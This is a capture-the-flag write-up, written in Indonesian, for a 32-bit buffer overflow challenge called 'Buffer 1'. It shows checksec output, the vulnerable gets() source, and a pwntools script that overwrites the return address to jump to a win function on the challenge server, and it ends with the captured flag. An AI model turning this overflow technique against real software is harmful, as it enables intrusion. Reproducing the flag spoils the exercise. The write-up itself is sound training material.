# Buffer 1

> **Description**: Control the return address Now we're cooking! You can overflow the buffer and return to the flag function

## Overview

| Property       | Detail                                                                                     |
| -------------- | ------------------------------------------------------------------------------------------ |
| Author         | Sanjay C / Palash Oswal                                                                    |
| Year           | 2022                                                                                       |
| Category       | `PWN`                                                                                      |
| Difficulty     | Medium                                                                                     |
| Challenge link | [Click me](https://learn.cylabacademy.org/library/258?page=1&workspace=true&search=buffer) |

## Analysis

Saya cek file dan securitynya

```bash
$ file vuln && checksec --file=./vuln

vuln: ELF 32-bit LSB executable, Intel i386, version 1 (SYSV), dynamically linked, interpreter /lib/ld-linux.so.2, BuildID[sha1]=44826ba2b5657a244e15ab679d7065d89dcc406e, for GNU/Linux 3.2.0, not stripped
RELRO           STACK CANARY      NX            PIE             RPATH      RUNPATH	Symbols		FORTIFY	Fortified	Fortifiable	FILE
Partial RELRO   No canary found   NX disabled   No PIE          No RPATH   No RUNPATH   49 Symbols	  No	0		3		./vuln
```

Setelah itu saya jalankan programnya seperti berikut:

```bash
$ ./vuln

Please enter your string: 
halo
Okay, time to return... Fingers Crossed... Jumping to 0x8049313
```

Didalam source code, program menyiapkan variabel sebagai berikut:

```c
#define BUFSIZE 32
#define FLAGSIZE 64
```

Setelah itu, didalam fungsi main akan memanggil fungsi vuln

```c
int main(int argc, char **argv){

  setvbuf(stdout, NULL, _IONBF, 0);
  
  gid_t gid = getegid();
  setresgid(gid, gid, gid);

  puts("Please enter your string: ");
  vuln();
  return 0;
}
```

Setelah itu fungsi vuln akan dipanggil
```c
void vuln(){
  char buf[BUFSIZE];
  gets(buf);

  printf("Okay, time to return... Fingers Crossed... Jumping to 0x%x\n", get_return_address());
}
```

## Exploitation

Saya selesaikan dengan solver berikut

```python
from pwn import *
import argparse
import os

# ==========================================
# CONFIGURATION
# ==========================================

# File executable target

HOST = "chatelaine.cylabacademy.net"
PORT = 35232

exe = "./vuln" 
elf = ELF(exe)
context.binary = elf
context.arch = elf.arch
context.log_level = "debug"

# ==========================================
# ARGUMENT PARSER
# ==========================================

parser = argparse.ArgumentParser(
    description="Pwntools Solver"
)

parser.add_argument(
    "mode",
    choices=["local", "remote"],
    help="Execution mode"
)

args = parser.parse_args()

# ==========================================
# CONNECTION
# ==========================================

def start():

    if args.mode == "local":

        log.info("Starting local process")

        return process(exe)

    elif args.mode == "remote":

        log.info(f"Connecting to {HOST}:{PORT}")

        return remote(HOST, PORT)


# ==========================================
# EXPLOIT / SOLVER
# ==========================================

def exploit(io):
    
    offset = 44 # buffsize + saved ebp 4
    winAddr = elf.sym['win']
    
    payload = b"A" * offset + p32(winAddr)
    print(hex(winAddr))
        
    sleep(0.5)
        
    io.sendline(payload)
    
    res = io.recv(timeout=20)
    
    print(res)


# ==========================================
# MAIN
# ==========================================

def main():

    io = start()

    exploit(io)
    
    io.interactive()


if __name__ == "__main__":
    main()
```

**Flag**: academy{addr3ss3s_ar3_3asy_34ce85eb}